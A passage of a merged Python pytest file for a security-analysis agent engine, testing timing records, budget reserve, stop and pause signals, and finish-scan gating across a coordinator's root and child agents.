@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_request_timings_land_in_run_record() -> None:
    started = datetime(2026, 10, 19, 12, 0, tzinfo=UTC)
    event = request_log.LlmRequestEvent(
        call_id="call-1",
        route="litellm",
        provider="openrouter",
        model="openrouter/deepseek/deepseek-v4.1-flash",
        api_host="openrouter.ai",
        streaming=True,
        outcome="success",
        status_code=200,
        provider_request_id=None,
        response_id="gen-1",
        error_type=None,
        error_message=None,
        started_at=started,
        finished_at=started + timedelta(milliseconds=4200),
        duration_ms=4200,
        input_tokens=90_000,
        output_tokens=600,
        cached_input_tokens=85_000,
        agent_id="agent-1",
        time_to_first_token_ms=900,
        details={"upstream_provider": "Together"},
    )
    state = ReportState.__new__(ReportState)
    state.run_record = {}
    try:
        set_global_report_state(state)
        record_llm_request(event)
    finally:
        set_global_report_state(None)

    assert state.run_record["llm_requests"] == [
        {
            "started_at": "2026-10-19T12:00:00+00:00",
            "agent_id": "agent-1",
            "model": "openrouter/deepseek/deepseek-v4.1-flash",
            "provider": "Together",
            "outcome": "success",
            "status": 200,
            "duration_ms": 4200,
            "ttft_ms": 900,
            "input_tokens": 90_000,
            "cached_tokens": 85_000,
            "output_tokens": 600,
            "retry_attempt": 0,
        }
    ]


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
async def test_tool_call_timings_land_in_run_record() -> None:
    hooks = ReportUsageHooks(model="m", record_tool_timings=True)
    context = SimpleNamespace(tool_call_id="call-1", context={"agent_id": "agent-1"})
    tool = SimpleNamespace(name="terminal_execute")
    state = ReportState.__new__(ReportState)
    state.run_record = {}
    try:
        set_global_report_state(state)
        await hooks.on_tool_start(context, MagicMock(), tool)  # type: ignore[arg-type]
        await hooks.on_tool_end(context, MagicMock(), tool, "ok")  # type: ignore[arg-type]
    finally:
        set_global_report_state(None)

    [entry] = state.run_record["tool_calls"]
    assert entry["agent_id"] == "agent-1"
    assert entry["tool"] == "terminal_execute"
    assert entry["duration_ms"] >= 0


# ============================================================================
# merged from test_e2e_budget_lifecycle__execution.py
# ============================================================================
# ============================================================================
# merged from test_e2e_budget_lifecycle.py
# ============================================================================
import asyncio  # noqa: E402
from typing import TYPE_CHECKING  # noqa: E402

import pytest  # noqa: E402
from security_analyzer.agent_engine.core.agents import AgentCoordinator, WaitKind  # noqa: E402
from security_analyzer.agent_engine.core.execution import _start_child_runner, run_agent_loop  # noqa: E402
from security_analyzer.agent_engine.core.hooks import BudgetExceededError  # noqa: E402
from security_analyzer.agent_engine.core.sessions import open_agent_session  # noqa: E402

from security_analyzer.agent_engine.core import execution  # noqa: E402

if TYPE_CHECKING:
    from collections.abc import AsyncIterator, Callable
    from pathlib import Path


MAX_BUDGET = 10.0
COST_PER_CALL = 1.0


class _FakeLedger:
    def __init__(self) -> None:
        self.cost = 0.0
        self.calls: list[str] = []

    def record_sdk_usage(self, **_kwargs: Any) -> None:
        return

    def get_total_llm_cost(self) -> float:
        return self.cost


class _FakeStream:
    def __init__(
        self,
        *,
        ledger: _FakeLedger,
        hooks: ReportUsageHooks,
        context: dict[str, Any],
        agent: Any,
        coordinator: AgentCoordinator,
    ) -> None:
        self._ledger = ledger
        self._hooks = hooks
        self._context = context
        self._agent = agent
        self._coordinator = coordinator
        self.run_loop_exception: BaseException | None = None
        self.final_output = None

    async def stream_events(self) -> AsyncIterator[Any]:
        agent_id = str(self._context.get("agent_id"))
        self._ledger.cost += COST_PER_CALL
        self._ledger.calls.append(agent_id)
        ctx_wrapper = MagicMock()
        ctx_wrapper.context = self._context
        try:
            await self._hooks.on_llm_end(ctx_wrapper, self._agent, MagicMock())
        except Exception as exc:  # noqa: BLE001
            self.run_loop_exception = exc
        # Stand in for the explicit yield tool a real turn ends with. Without it
        # every turn looks like a forgotten tool call and burns the recovery
        # budget, which is a different scenario from the one under test here.
        if self._coordinator.statuses.get(agent_id) == "running":
            wait_kind: WaitKind = "user" if self._context.get("parent_id") is None else "agents"
            await self._coordinator.park_waiting(agent_id, wait_kind=wait_kind)
        items: tuple[Any, ...] = ()
        for item in items:
            yield item

    def cancel(self, mode: str = "immediate") -> None:  # noqa: ARG002
        return


def _fake_runner(ledger: _FakeLedger, coordinator: AgentCoordinator) -> Any:
    class _FakeRunner:
        @staticmethod
        def run_streamed(
            agent: Any,
            input: Any,  # noqa: A002, ARG004
            *,
            run_config: Any,  # noqa: ARG004
            context: dict[str, Any],
            max_turns: int,  # noqa: ARG004
            session: Any,  # noqa: ARG004
            hooks: ReportUsageHooks,
        ) -> _FakeStream:
            return _FakeStream(
                ledger=ledger,
                hooks=hooks,
                context=context,
                agent=agent,
                coordinator=coordinator,
            )

    return _FakeRunner


async def _noop_compact(*_args: Any, **_kwargs: Any) -> bool:
    return False


async def _wait_until(predicate: Callable[[], bool], *, timeout: float = 5.0) -> None:
    async def _poll() -> None:
        while not predicate():
            await asyncio.sleep(0.01)

    await asyncio.wait_for(_poll(), timeout=timeout)


@pytest.mark.asyncio
@pytest.mark.skip(reason="AI spend-limit enforcement was replaced by usage-only accounting")
async def test_full_budget_lifecycle_reserve_then_cap(  # noqa: PLR0915
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    ledger = _FakeLedger()
    hooks = ReportUsageHooks(model="test-model", max_budget_usd=MAX_BUDGET)
    coordinator = AgentCoordinator()
    monkeypatch.setattr(execution, "Runner", _fake_runner(ledger, coordinator))
    monkeypatch.setattr(execution, "_compact_session", _noop_compact)

    db_path = tmp_path / "agents.sqlite"
    sessions: list[Any] = []
    run_config = MagicMock()

    await coordinator.register("root", "riftavyr", parent_id=None)
    root_session = open_agent_session("root", db_path)
    sessions.append(root_session)

    root_exc: list[BaseException] = []

    async def _root_loop() -> None:
        try:
            await run_agent_loop(
                agent=MagicMock(),
                initial_input=[],
                run_config=run_config,
                context={"agent_id": "root", "parent_id": None},
                max_turns=500,
                coordinator=coordinator,
                agent_id="root",
                interactive=True,
                session=root_session,
                start_parked=True,
                hooks=hooks,
            )
        except BaseException as exc:
            root_exc.append(exc)
            raise

    with patch("security_analyzer.agent_engine.core.hooks.get_global_report_state", return_value=ledger):
        root_task = asyncio.create_task(_root_loop())
        await asyncio.sleep(0.05)

        for child_id in ("child-a", "child-b"):
            await coordinator.register(child_id, "recon", parent_id="root")
            await _start_child_runner(
                parent_ctx={"agent_id": "root", "parent_id": None},
                coordinator=coordinator,
                agents_db_path=db_path,
                sessions_to_close=sessions,
                run_config=run_config,
                max_turns=500,
                interactive=True,
                child_agent=MagicMock(),
                child_id=child_id,
                name=f"recon-{child_id}",
                parent_id="root",
                task="probe things",
                skills=[],
                initial_input=[],
                hooks=hooks,
            )
        await _wait_until(lambda: ledger.cost >= 2.0)
        reserve_before = coordinator.reserve_stopped
        assert reserve_before is False

        async def _wait_spend_above(amount: float) -> None:
            await _wait_until(lambda: ledger.cost > amount)

        turn = 0
        while ledger.cost < MAX_BUDGET * 0.90 - 1e-9:
            target = ("child-a", "child-b")[turn % 2]
            spent_before = ledger.cost
            assert await coordinator.send(target, {"from": "user", "content": "keep going"})
            await _wait_spend_above(spent_before)
            turn += 1

        await _wait_until(lambda: coordinator.reserve_stopped)

        await _wait_until(
            lambda: (
                coordinator.statuses["child-a"] == "stopped"
                and coordinator.statuses["child-b"] == "stopped"
            )
        )

        assert coordinator.reserve_stopped is True

        await _wait_until(lambda: coordinator.budget_stopped)
        assert ledger.cost == pytest.approx(MAX_BUDGET)

        assert len(ledger.calls) == 10
        assert set(ledger.calls[:9]) == {"child-a", "child-b"}
        assert ledger.calls[9] == "root"

        root_items = await root_session.get_items()
        notices = [item for item in root_items if "Budget reserve" in str(item)]
        assert len(notices) == 1

        with pytest.raises(BudgetExceededError):
            await root_task
        assert root_exc and isinstance(root_exc[0], BudgetExceededError)

        assert {aid: str(status) for aid, status in coordinator.statuses.items()} == {
            "root": "stopped",
            "child-a": "stopped",
            "child-b": "stopped",
        }
        assert coordinator.budget_stopped is True
        assert coordinator.reserve_stopped is True

    for session in sessions:
        session.close()


@pytest.mark.asyncio
@pytest.mark.skip(reason="AI spend-limit enforcement was replaced by usage-only accounting")
async def test_respawned_children_after_reserve_never_spend(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    ledger = _FakeLedger()
    ledger.cost = 9.5
    hooks = ReportUsageHooks(model="test-model", max_budget_usd=MAX_BUDGET)
    monkeypatch.setattr(execution, "_compact_session", _noop_compact)

    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child-a", "recon", parent_id="root")
    snap = await coordinator.snapshot()
    snap["reserve_stopped"] = True

    restored = AgentCoordinator()
    await restored.restore(snap)
    assert restored.reserve_stopped is True
    monkeypatch.setattr(execution, "Runner", _fake_runner(ledger, restored))

    sessions: list[Any] = []
    with patch("security_analyzer.agent_engine.core.hooks.get_global_report_state", return_value=ledger):
        await _start_child_runner(
            parent_ctx={"agent_id": "root", "parent_id": None},
            coordinator=restored,
            agents_db_path=tmp_path / "agents.sqlite",
            sessions_to_close=sessions,
            run_config=MagicMock(),
            max_turns=500,
            interactive=True,
            child_agent=MagicMock(),
            child_id="child-a",
            name="recon-child-a",
            parent_id="root",
            task="probe things",
            skills=[],
            initial_input=[],
            hooks=hooks,
        )
        await _wait_until(lambda: restored.statuses["child-a"] == "stopped")

    assert ledger.cost == pytest.approx(9.5)
    assert ledger.calls == []
    for session in sessions:
        session.close()


@pytest.mark.asyncio
@pytest.mark.skip(reason="AI spend-limit enforcement was replaced by usage-only accounting")
async def test_resumed_parked_root_after_reserve_is_renotified_and_finalizes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    ledger = _FakeLedger()
    ledger.cost = 9.0
    hooks = ReportUsageHooks(model="test-model", max_budget_usd=MAX_BUDGET)
    monkeypatch.setattr(execution, "_compact_session", _noop_compact)

    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.set_status("root", "waiting")
    snap = await coordinator.snapshot()
    snap["reserve_stopped"] = True

    restored = AgentCoordinator()
    await restored.restore(snap)
    assert restored.reserve_stopped is True
    monkeypatch.setattr(execution, "Runner", _fake_runner(ledger, restored))

    root_session = open_agent_session("root", tmp_path / "agents.sqlite")
    with patch("security_analyzer.agent_engine.core.hooks.get_global_report_state", return_value=ledger):
        root_task = asyncio.create_task(
            run_agent_loop(
                agent=MagicMock(),
                initial_input=[],
                run_config=MagicMock(),
                context={"agent_id": "root", "parent_id": None},
                max_turns=500,
                coordinator=restored,
                agent_id="root",
                interactive=True,
                session=root_session,
                start_parked=True,
                hooks=hooks,
            )
        )
        with pytest.raises(BudgetExceededError):
            await asyncio.wait_for(root_task, timeout=5.0)

    assert ledger.calls == ["root"]
    assert ledger.cost == pytest.approx(MAX_BUDGET)
    root_items = await root_session.get_items()
    notices = [item for item in root_items if "Budget reserve" in str(item)]
    assert len(notices) == 1
    root_session.close()


@pytest.mark.asyncio
@pytest.mark.skip(reason="AI spend-limit enforcement was replaced by usage-only accounting")
async def test_interactive_budget_pause_then_user_message_extends_and_resumes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    ledger = _FakeLedger()
    ledger.cost = 9.0
    hooks = ReportUsageHooks(model="test-model", max_budget_usd=MAX_BUDGET, interactive=True)
    coordinator = AgentCoordinator()
    monkeypatch.setattr(execution, "Runner", _fake_runner(ledger, coordinator))
    monkeypatch.setattr(execution, "_compact_session", _noop_compact)

    coordinator.set_budget_extender(hooks.extend_budget)
    await coordinator.register("root", "riftavyr", parent_id=None)
    root_session = open_agent_session("root", tmp_path / "agents.sqlite")

    with patch("security_analyzer.agent_engine.core.hooks.get_global_report_state", return_value=ledger):
        root_task = asyncio.create_task(
            run_agent_loop(
                agent=MagicMock(),
                initial_input=[],
                run_config=MagicMock(),
                context={"agent_id": "root", "parent_id": None},
                max_turns=500,
                coordinator=coordinator,
                agent_id="root",
                interactive=True,
                session=root_session,
                start_parked=True,
                hooks=hooks,
            )
        )
        await asyncio.sleep(0.05)

        assert await coordinator.send("root", {"from": "user", "content": "go"})
        await _wait_until(lambda: coordinator.budget_paused)
        assert coordinator.statuses["root"] == "budget_paused"
        assert ledger.cost == pytest.approx(MAX_BUDGET)
        assert not root_task.done()
        assert coordinator.budget_stopped is False

        assert await coordinator.send("root", {"from": "user", "content": "keep going"})
        await _wait_until(lambda: not coordinator.budget_paused)
        await _wait_until(lambda: ledger.cost > MAX_BUDGET)
        await _wait_until(lambda: coordinator.statuses["root"] == "waiting")
        assert not root_task.done()

        root_task.cancel()
        await root_task

    root_session.close()


# ============================================================================
# merged from test_execution.py
# ============================================================================
"""Tests for the scan-wide budget-stop signal on the agent coordinator."""


import contextlib  # noqa: E402
from typing import cast  # noqa: E402

from agents import RunConfig  # noqa: E402
from agents.exceptions import MaxTurnsExceeded  # noqa: E402
from agents.items import MessageOutputItem  # noqa: E402
from agents.memory import SQLiteSession  # noqa: E402
from agents.run_config import CallModelData, ModelInputData  # noqa: E402
from agents.tool_context import ToolContext  # noqa: E402
from openai.types.responses import ResponseOutputRefusal  # noqa: E402
from security_analyzer.agent_engine.core.execution import (  # noqa: E402
    _notify_root_on_budget_reserve,
    notify_parent_on_terminal,
)
from security_analyzer.agent_engine.core.sessions import seed_initial_input  # noqa: E402
from security_analyzer.agent_engine.tools.agents_graph.tools import agent_finish, stop_agent  # noqa: E402

from security_analyzer.agent_engine.tools.finish.tool import finish_scan  # noqa: E402

_NO_STREAM_EVENTS: list[Any] = []


class _StructuredRefusalStream:
    def __init__(self, refusal: str) -> None:
        self.run_loop_exception: BaseException | None = None
        self.new_items = [
            MessageOutputItem(
                agent=MagicMock(),
                raw_item=ResponseOutputMessage(
                    id="msg-refusal",
                    content=[ResponseOutputRefusal(type="refusal", refusal=refusal)],
                    role="assistant",
                    status="completed",
                    type="message",
                ),
            )
        ]

    async def stream_events(self) -> Any:
        for event in _NO_STREAM_EVENTS:
            yield event

    def cancel(self, mode: str = "immediate") -> None:  # noqa: ARG002
        return


async def _call_finish_scan(
    coordinator: AgentCoordinator, agent_id: str, parent_id: str | None
) -> dict[str, Any]:
    ctx = ToolContext(
        context={"coordinator": coordinator, "agent_id": agent_id, "parent_id": parent_id},
        tool_name="finish_scan",
        tool_call_id="call-1",
        tool_arguments="{}",
    )
    fields = ("executive_summary", "methodology", "technical_analysis", "recommendations")
    result: str = await finish_scan.on_invoke_tool(ctx, json.dumps(dict.fromkeys(fields, "x")))
    parsed: dict[str, Any] = json.loads(result)
    return parsed


async def _call_agent_finish(
    coordinator: AgentCoordinator,
    agent_id: str,
    parent_id: str | None,
    *,
    report_to_parent: bool,
) -> dict[str, Any]:
    ctx = ToolContext(
        context={"coordinator": coordinator, "agent_id": agent_id, "parent_id": parent_id},
        tool_name="agent_finish",
        tool_call_id="call-1",
        tool_arguments="{}",
    )
    result: str = await agent_finish.on_invoke_tool(
        ctx,
        json.dumps({"result_summary": "done", "report_to_parent": report_to_parent}),
    )
    parsed: dict[str, Any] = json.loads(result)
    return parsed


async def _call_stop_agent(
    coordinator: AgentCoordinator, agent_id: str, target_agent_id: str
) -> dict[str, Any]:
    ctx = ToolContext(
        context={"coordinator": coordinator, "agent_id": agent_id},
        tool_name="stop_agent",
        tool_call_id="call-1",
        tool_arguments="{}",
    )
    result: str = await stop_agent.on_invoke_tool(
        ctx, json.dumps({"target_agent_id": target_agent_id})
    )
    parsed: dict[str, Any] = json.loads(result)
    return parsed


@pytest.mark.asyncio
async def test_reserve_stop_notifies_root_once(monkeypatch: pytest.MonkeyPatch) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child-a", "recon", parent_id="root")
    await coordinator.register("child-b", "recon", parent_id="root")

    sent: list[tuple[str, dict[str, Any]]] = []

    async def _record(target_agent_id: str, message: dict[str, Any]) -> bool:
        sent.append((target_agent_id, message))
        return True

    monkeypatch.setattr(coordinator, "send", _record)

    await _notify_root_on_budget_reserve(coordinator)
    await _notify_root_on_budget_reserve(coordinator)

    assert len(sent) == 1
    target, message = sent[0]
    assert target == "root"
    assert message["type"] == "budget_reserve_stop"
    assert "finish_scan" in str(message["content"])


@pytest.mark.asyncio
async def test_reserve_notice_names_the_root_finish_tool(monkeypatch: pytest.MonkeyPatch) -> None:
    coordinator = AgentCoordinator()
    coordinator.root_finish_tool = "finish_pr_review"
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child-a", "recon", parent_id="root")

    sent: list[dict[str, Any]] = []

    async def _record(_target_agent_id: str, message: dict[str, Any]) -> bool:
        sent.append(message)
        return True

    monkeypatch.setattr(coordinator, "send", _record)

    await _notify_root_on_budget_reserve(coordinator)

    assert "call finish_pr_review" in str(sent[0]["content"])
    assert "finish_scan" not in str(sent[0]["content"])


@pytest.mark.asyncio
async def test_concurrent_reserve_claims_yield_single_root() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    for i in range(12):
        await coordinator.register(f"child-{i}", "recon", parent_id="root")

    results = await asyncio.gather(*(coordinator.claim_reserve_notification() for _ in range(12)))

    assert results.count("root") == 1
    assert all(r is None for r in results if r != "root")


@pytest.mark.asyncio
async def test_claim_reserve_sets_flag_and_wakes_parked_agents() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")

    flag_before = coordinator.reserve_stopped
    assert flag_before is False
    waiter = asyncio.create_task(coordinator.wait_for_message("child"))
    await asyncio.sleep(0)
    assert not waiter.done()

    await coordinator.claim_reserve_notification()

    flag_after = coordinator.reserve_stopped
    assert flag_after is True
    await asyncio.wait_for(waiter, timeout=1.0)


@pytest.mark.asyncio
async def test_finish_scan_bypasses_active_agent_guard_after_reserve() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    await coordinator.set_status("child", "running")

    blocked = await _call_finish_scan(coordinator, "root", None)
    assert blocked["scan_completed"] is False
    assert blocked["active_agents"]

    await coordinator.claim_reserve_notification()

    finished = await _call_finish_scan(coordinator, "root", None)
    assert finished["scan_completed"] is True
    assert coordinator.statuses["root"] == "completed"


@pytest.mark.asyncio
async def test_finish_scan_gate_ignores_sub_agent_caller() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    await coordinator.set_status("child", "running")

    result = await _call_finish_scan(coordinator, "child", "root")
    assert "active_agents" not in result
    assert result["success"] is False
    assert "root" in result["error"]


@pytest.mark.asyncio
async def test_reserve_stop_notify_noop_without_root(monkeypatch: pytest.MonkeyPatch) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("child", "recon", parent_id="missing")

    sent: list[tuple[str, dict[str, Any]]] = []

    async def _record(target_agent_id: str, message: dict[str, Any]) -> bool:
        sent.append((target_agent_id, message))
        return True

    monkeypatch.setattr(coordinator, "send", _record)
    await _notify_root_on_budget_reserve(coordinator)

    assert sent == []


@pytest.mark.asyncio
async def test_snapshot_round_trip_preserves_stop_flags() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.trigger_budget_stop()
    await coordinator.claim_reserve_notification()

    snap = await coordinator.snapshot()
    assert snap["budget_stopped"] is True
    assert snap["reserve_stopped"] is True

    restored = AgentCoordinator()
    await restored.restore(snap)
    assert restored.budget_stopped is True
    assert restored.reserve_stopped is True


@pytest.mark.asyncio
async def test_legacy_snapshot_without_stop_flags_defaults_to_false() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    snap = await coordinator.snapshot()
    del snap["budget_stopped"]
    del snap["reserve_stopped"]

    restored = AgentCoordinator()
    await restored.restore(snap)
    assert restored.budget_stopped is False
    assert restored.reserve_stopped is False


@pytest.mark.asyncio
async def test_randomized_reserve_claim_race_many_interleavings() -> None:
    for seed in range(25):
        coordinator = AgentCoordinator()
        await coordinator.register("root", "riftavyr", parent_id=None)
        child_ids = [f"child-{i}" for i in range(8)]
        for child_id in child_ids:
            await coordinator.register(child_id, "recon", parent_id="root")

        waiters = [asyncio.create_task(coordinator.wait_for_message(cid)) for cid in child_ids]
        await asyncio.sleep(0)

        async def _claim(delay: float, coord: AgentCoordinator = coordinator) -> str | None:
            await asyncio.sleep(delay)
            return await coord.claim_reserve_notification()

        delays = [((seed * 31 + i * 17) % 50) / 10_000 for i in range(len(child_ids))]
        results = await asyncio.gather(*(_claim(delay) for delay in delays))

        assert results.count("root") == 1, f"seed {seed}: expected exactly one winner"
        await asyncio.wait_for(asyncio.gather(*waiters), timeout=1.0)
        assert coordinator.reserve_stopped is True


@pytest.mark.asyncio
async def test_reserve_claim_never_loses_root_wake() -> None:
    for _ in range(10):
        coordinator = AgentCoordinator()
        await coordinator.register("root", "riftavyr", parent_id=None)
        await coordinator.register("child", "recon", parent_id="root")

        root_waiter = asyncio.create_task(coordinator.wait_for_message("root"))
        await asyncio.sleep(0)
        assert not root_waiter.done()

        await coordinator.claim_reserve_notification()
        await asyncio.sleep(0)

        async with coordinator._lock:
            coordinator.pending_counts["root"] = 1
            coordinator.runtimes["root"].wake.set()

        await asyncio.wait_for(root_waiter, timeout=1.0)


@pytest.mark.asyncio
async def test_budget_stop_takes_precedence_over_reserve_for_all_roles() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    await coordinator.claim_reserve_notification()
    await coordinator.trigger_budget_stop()

    await asyncio.wait_for(coordinator.wait_for_message("root"), timeout=1.0)
    await asyncio.wait_for(coordinator.wait_for_message("child"), timeout=1.0)
    assert coordinator.budget_stopped is True
    assert coordinator.reserve_stopped is True


@pytest.mark.asyncio
async def test_root_not_released_by_reserve_alone() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")

    await coordinator.claim_reserve_notification()

    root_waiter = asyncio.create_task(coordinator.wait_for_message("root"))
    await asyncio.sleep(0.02)
    assert not root_waiter.done()

    root_waiter.cancel()
    with contextlib.suppress(asyncio.CancelledError):
        await root_waiter


@pytest.mark.asyncio
async def test_snapshot_during_concurrent_claims_is_consistent() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    for i in range(6):
        await coordinator.register(f"child-{i}", "recon", parent_id="root")

    claims = [asyncio.create_task(coordinator.claim_reserve_notification()) for _ in range(6)]
    snap = await coordinator.snapshot()
    await asyncio.gather(*claims)

    assert isinstance(snap["reserve_stopped"], bool)
    final_snap = await coordinator.snapshot()
    assert final_snap["reserve_stopped"] is True

    restored = AgentCoordinator()
    await restored.restore(final_snap)
    assert restored.reserve_stopped is True
    assert await restored.claim_reserve_notification() is None


@pytest.mark.asyncio
async def test_budget_stop_sets_flag() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)

    assert coordinator.budget_stopped is False
    await coordinator.trigger_budget_stop()
    assert coordinator.budget_stopped is True


@pytest.mark.asyncio
async def test_budget_stop_unblocks_parked_agent() -> None:
    # A parent parked in wait_for_message (awaiting a child) must be released so
    # it can exit, no matter where in the tree the budget limit was hit.
    coordinator = AgentCoordinator()
    await coordinator.register("parent", "riftavyr", parent_id=None)

    waiter = asyncio.create_task(coordinator.wait_for_message("parent"))
    await asyncio.sleep(0)  # let the waiter park
    assert not waiter.done()

    await coordinator.trigger_budget_stop()
    await asyncio.wait_for(waiter, timeout=1.0)


@pytest.mark.asyncio
async def test_wait_for_message_returns_immediately_after_budget_stop() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("agent", "recon", parent_id="parent")
    await coordinator.trigger_budget_stop()

    # No pending messages, but the stop flag short-circuits the wait.
    await asyncio.wait_for(coordinator.wait_for_message("agent"), timeout=1.0)


@pytest.mark.asyncio
async def test_pause_for_budget_sets_flag_and_status() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)

    await coordinator.pause_for_budget("root")
    assert coordinator.budget_paused is True
    assert coordinator.statuses["root"] == "budget_paused"


@pytest.mark.asyncio
async def test_resume_from_budget_pause_extends_and_nudges(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child-a", "recon", parent_id="root")
    await coordinator.register("child-b", "recon", parent_id="root")
    await coordinator.pause_for_budget("root")
    await coordinator.pause_for_budget("child-a")
    await coordinator.pause_for_budget("child-b")

    extensions: list[int] = []
    coordinator.set_budget_extender(lambda: extensions.append(1))

    sent: list[tuple[str, dict[str, Any]]] = []

    async def _record(target_agent_id: str, message: dict[str, Any]) -> bool:
        sent.append((target_agent_id, message))
        return True

    monkeypatch.setattr(coordinator, "send", _record)

    await coordinator.resume_from_budget_pause(exclude="root")

    assert coordinator.budget_paused is False
    assert len(extensions) == 1
    assert all(coordinator.statuses[aid] == "waiting" for aid in ("root", "child-a", "child-b"))
    assert sorted(target for target, _ in sent) == ["child-a", "child-b"]
    assert all(message["type"] == "budget_extended" for _, message in sent)

    await coordinator.resume_from_budget_pause(exclude="root")
    assert len(extensions) == 1


@pytest.mark.asyncio
async def test_user_send_resumes_budget_pause(tmp_path: Any) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    session = SQLiteSession("root", tmp_path / "agents.db")
    await coordinator.attach_runtime("root", session=session)
    await coordinator.pause_for_budget("root")

    extensions: list[int] = []
    coordinator.set_budget_extender(lambda: extensions.append(1))

    delivered = await coordinator.send("root", {"from": "user", "content": "keep going"})

    assert delivered is True
    assert coordinator.budget_paused is False
    assert len(extensions) == 1
    assert coordinator.statuses["root"] == "waiting"
    assert coordinator.pending_counts["root"] == 1
    session.close()


@pytest.mark.asyncio
async def test_non_user_send_does_not_resume_budget_pause(tmp_path: Any) -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    session = SQLiteSession("root", tmp_path / "agents.db")
    await coordinator.attach_runtime("root", session=session)
    await coordinator.pause_for_budget("root")

    extensions: list[int] = []
    coordinator.set_budget_extender(lambda: extensions.append(1))

    await coordinator.send("root", {"from": "system", "content": "status"})

    assert coordinator.budget_paused is True
    assert extensions == []
    assert coordinator.statuses["root"] == "budget_paused"
    session.close()


@pytest.mark.asyncio
async def test_user_send_starts_fresh_resume_attempt_after_failure() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    await coordinator.park_waiting("child", wait_kind="stalled")
    await coordinator.record_recovery("child")
    await coordinator.record_idle_resume("child")
    await coordinator.set_status("child", "failed", error="provider rejected request")
    assert await coordinator.claim_parent_notice("child") is True

    delivered = await coordinator.send("child", {"from": "user", "content": "try again"})

    assert delivered is True
    assert coordinator.statuses["child"] == "waiting"
    assert coordinator.pending_counts["child"] == 1
    assert "child" not in coordinator.errors
    assert "child" not in coordinator.wait_kinds
    assert "child" not in coordinator.recovery_counts
    assert "child" not in coordinator.idle_resume_counts
    assert await coordinator.claim_parent_notice("child") is True


@pytest.mark.asyncio
async def test_non_user_send_preserves_failed_resume_state() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.register("child", "recon", parent_id="root")
    await coordinator.park_waiting("child", wait_kind="stalled")
    await coordinator.record_recovery("child")
    await coordinator.record_idle_resume("child")
    await coordinator.set_status("child", "failed", error="provider rejected request")

    delivered = await coordinator.send("child", {"from": "root", "content": "status"})

    assert delivered is True
    assert coordinator.statuses["child"] == "failed"
    assert coordinator.errors["child"] == "provider rejected request"
    assert coordinator.wait_kinds["child"] == "stalled"
    assert coordinator.recovery_counts["child"] == 1
    assert coordinator.idle_resume_counts["child"] == 1


@pytest.mark.asyncio
async def test_reset_budget_stops_clears_pause_and_normalizes_statuses() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.trigger_budget_stop()
    await coordinator.claim_reserve_notification()
    await coordinator.pause_for_budget("root")

    await coordinator.reset_budget_stops(budget_stopped=False, reserve_stopped=False)

    assert coordinator.budget_stopped is False
    assert coordinator.reserve_stopped is False
    assert coordinator.budget_paused is False
    assert coordinator.statuses["root"] == "waiting"


@pytest.mark.asyncio
async def test_reset_budget_stops_can_preserve_pause() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.pause_for_budget("root")

    await coordinator.reset_budget_stops(
        budget_stopped=False, reserve_stopped=False, budget_paused=True
    )

    assert coordinator.budget_paused is True
    assert coordinator.statuses["root"] == "budget_paused"


@pytest.mark.asyncio
async def test_snapshot_round_trip_preserves_budget_pause() -> None:
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
    await coordinator.pause_for_budget("root")

    snap = await coordinator.snapshot()
    assert snap["budget_paused"] is True

    restored = AgentCoordinator()
    await restored.restore(snap)
    assert restored.budget_paused is True
    assert restored.statuses["root"] == "budget_paused"


@pytest.mark.asyncio
@pytest.mark.parametrize("status", ["completed", "stopped", "failed", "crashed"])
async def test_terminal_child_wakes_parked_parent(tmp_path: Any, status: str) -> None:
    # Regression for #870 and #947: a child reaching any terminal state - including a
    # plain "completed" - must wake the parent parked in wait_for_agents, so the root
    # can finalize the scan instead of hanging for a report that never arrives.
    coordinator = AgentCoordinator()
    await coordinator.register("root", "riftavyr", parent_id=None)
